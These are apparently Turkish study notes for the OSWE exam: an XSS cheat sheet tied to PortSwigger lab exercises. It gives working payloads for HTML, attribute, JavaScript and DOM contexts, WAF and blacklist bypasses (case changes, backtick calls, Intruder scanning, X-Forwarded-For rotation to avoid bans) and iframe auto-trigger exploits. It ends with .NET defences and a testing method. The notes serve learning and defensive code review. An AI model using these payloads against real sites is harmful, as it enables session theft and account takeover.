# XSS Cheat Sheet (OSWE odaklı + .NET secure code review)

> **Kural:** Payload ezberden değil, **context'e göre** seçilir. "Neyin encode edildiğine bak, saldırıyı ona göre kur." WAF varsa ezber payload değil, Intruder ile izinli tag/event tara.

---

## 0. Tanım ve türler

**XSS:** Saldırganın kurbanın tarayıcısında JavaScript çalıştırması. Sonuç: cookie/oturum çalma, kurban adına işlem, keylogging, hesap ele geçirme.

| Tür | Payload nerede | Tetiklenme | Tıklama gerekir mi |
|-----|----------------|------------|--------------------|
| **Reflected** | URL/istekte, cevaba yansır | Zararlı linke tıklayınca | Evet |
| **Stored** | Sunucuda kayıtlı (yorum, profil) | Sayfayı açan herkeste | Hayır |
| **DOM-based** | Tamamen client-side JS | Source→sink akışı | Değişir |

**Özü:** Girdinin bir **execution context**'e düşmesi (`<script>` bloğu, event handler, `javascript:` URL). Düz `alert()` metin olarak çalışmaz; onu çalıştıracak **taşıyıcı** gerekir.

---

## 1. Context #1 — Between HTML tags (HTML text)

Girdi `<div>GİRDİN</div>` gibi iki etiket arasına düşüyor, encode yoksa:
```html
<script>alert(1)</script>
```
Etiket/attribute bloklanırsa → Bölüm 4 (WAF).

---

## 2. Context #2 — HTML tag attribute

Girdi attribute değerinin içinde: `<input value="GİRDİN">`.

**2a. Tırnak açıksa** → value'dan çık, event handler ekle:
```
" onmouseover="alert(1)
" onmouseenter="alert(1)
" autofocus onfocus="alert(1)
```

**2b. `href`/scriptable attribute** → pseudo-protocol (tırnaktan çıkmaya gerek yok):
```
javascript:alert(document.domain)
```

**2c. Kritik kural:** `<>` encode edilip tırnak unutulursa → tag enjekte edemezsin ama **attribute breakout + event handler** çalışır. Çok yaygın yarım savunma.

---

## 3. Context #3 — JavaScript (script bloğu içi)

Girdi `<script>`'teki string'e düşüyor: `var x='GİRDİN';`.
- **Tırnak açıksa:** `'-alert(1)-'` veya `';alert(1)//`
- **`</script>` ile çıkış** (`<>` açıksa): `</script><img src=x onerror=alert(1)>`
- **Parantez bloklanırsa:** `onerror=alert;throw 1` (throw ile parantezsiz çağrı)
- **Template literal (`` ` `` içi):** `${alert(document.domain)}`

---

## 4. WAF bypass — "most tags/attributes blocked" METODOLOJİSİ

Ezber payload çalışmaz; WAF known-bad'leri bilir. Mantık: **"Neyi bloklamıyor?"** diye sistematik tara (brute-force).

**Adım 1 — İzin verilen ETİKET:**
- İsteği Intruder'a gönder, pozisyon `<§§>`
- [XSS cheat sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet) → **"Copy tags to clipboard"** → payload listesi
- Attack → farklı uzunluk/200 dönen = izin verilen etiket (genelde `body`)

**Adım 2 — İzin verilen EVENT:**
- Pozisyon `<body%20§§=1>`, **"Copy events to clipboard"** → attack → farklı döneni bul

**Adım 3 — Birleştir:** `<body onresize=print()>`

**Adım 4 — "No interaction" tetikleme:** İzinli event pasifse (onresize), exploit server'da iframe ile otomatik tetikle:
```html
<iframe src="https://LAB-ID.web-security-academy.net/?search=%22%3E%3Cbody%20onresize%3Dprint()%3E" onload=this.style.width='100px'></iframe>
```
- URL-encode: `%22`=`"` `%3E`=`>` `%3C`=`<` `%20`=boşluk `%3D`=`=`
- iframe genişliği değişir → içteki body resize → `onresize=print()` tetiklenir
- ⚠️ Payload sonuna **fazladan `/` koyma** → `print()/` geçersiz JS, çalışmaz

### 4b. Blacklist / birebir string filtresi (case + backtick)
Filtre **tam string** arıyorsa (`onerror`, `alert(`), aynı semantiği farklı sözdizimiyle yaz — browser esnek yorumlar, filtre kalıbı kaçırır.
```
<img src=1 oNeRror=alert`1`>
```
- **`oNeRror` (case):** filtre `onerror`'u case-sensitive arıyor; HTML attribute adları **case-insensitive** → browser çalıştırır, filtre göremez.
- **`alert\`1\`` (backtick):** filtre `alert(`'ı arıyor; JS **tagged template literal** ile `alert\`1\`` = `alert("1")` → parantezsiz çağrı. `1`'in önünde ve sonunda birer backtick.
- Diğer varyantlar: farklı tag (`<svg onload=...>`, `<body onload=...>`), nadir event handler.
- **Ders:** blacklist + birebir eşleştirme zayıf; case/backtick/alternatif syntax ile aşılır. (WebSocket chat XSS lab'ında çalıştı — her denemede ban için `X-Forwarded-For` değiştir.)

---

## 5. DOM-based XSS — source → sink

Sunucuya gitmeden, client JS'in kontrol edilebilir **source**'tan alıp tehlikeli **sink**'e yazmasıyla.

| Source | Sink |
|--------|------|
| `location.search`/`.hash`/`.href` | `document.write()` |
| `document.referrer` | `innerHTML`/`outerHTML` |
| `window.name` | `eval()`/`setTimeout()` |
| `postMessage` (`e.data`) | jQuery `html()`, `$()` |

**5a. document.write + location.search** → `<img src="...searchTerms=GİRDİN">`, attribute'tan çık:
```
"><svg onload=alert(1)>
```

**5b. document.write + select element** → girdi `<option>` (bir `<select>` içinde). Select içi özel parse → hem option hem select kapat:
```
</option></select><img src=x onerror=alert(1)>
```

**5c. Web messages (postMessage)** → `innerHTML = e.data`:
```html
<iframe src="https://LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('<img src=x onerror=print()>','*')"></iframe>
```
- ⚠️ `innerHTML` **`<script>` çalıştırmaz** → event handler şart
- `'*'` = origin ne olursa gönder; zafiyet: `e.origin` kontrol edilmiyor

---

## 6. Payload refleksleri

- **Event handler için kapanış etiketi GEREKMEZ** → `<body onresize=...>` yeter. Event, açılış etiketi parse edilince kaydedilir.
- `<img src=x onerror=...>` → bozuk src → onerror
- `<svg onload=...>` → yüklenince onload (bozuk src gerekmez)
- `<img onload=...>` ❌ en sık hata (bozuk src'de onload çalışmaz)
- `innerHTML` + `<script>` → çalışmaz, event handler kullan
- "Deliver to victim" → kod **botun tarayıcısında** çalışır, sen görmezsin; backend tespit eder. Kendin görmek için "View exploit"
- Delivery lab'ları `print()` ister (botta güvenilir tespit), kanıt mekanizması

---

## 7. .NET / secure code review (mülakat)

| Kaynak | Fix |
|--------|-----|
| `@Html.Raw(userInput)` | Kaçın; `@value` kullan (Razor otomatik HTML-encode) |
| Manuel/yarım encode (sadece `<>`) | **Context-aware output encoding** (HTML/attribute/JS/URL ayrı) |
| `innerHTML = userData` (client) | `textContent` veya DOMPurify |
| Inline script'e sunucu verisi | JSON-encode + context kaçışı |

**Savunma katmanları:** context-aware encoding (ana) · CSP header (`script-src 'self'`) · HttpOnly cookie (XSS ile `document.cookie` okunamaz) · input validation (tamamlayıcı).

**Mülakat — "Neden context-aware encoding?"** → Aynı girdi HTML/attribute/JS context'lerinde farklı karakterlerle tehlikeli. Sadece `<>` encode → attribute (tırnak breakout) ve JS context'te açık kalır. Örn: `" onmouseenter="alert(1)"`.

---

## 8. Test metodolojisi

1. Benzersiz string gönder (`fatihtest123`)
2. Kaynakta nerede/kaç yerde yansıdı bul
3. Her yansıma için context belirle (text/attribute/JS/URL)
4. Hangi karakter filtreli/encode? (`< > " ' \`)
5. Context + açık karaktere göre payload
6. Filtre varsa → Intruder ile tag/event tara (Bölüm 4)
7. Etkileşim yasaksa → exploit server + iframe ile otomatik tetikle

---

## Çözülen lab'lar
- Stored XSS into HTML context with nothing encoded
- DOM XSS in `document.write` sink using source `location.search`
- DOM XSS in `document.write` sink inside a select element
- DOM XSS using web messages
- Reflected XSS into HTML context with most tags and attributes blocked (WAF + Intruder + iframe-resize)
- Reflected XSS into attribute with angle brackets HTML-encoded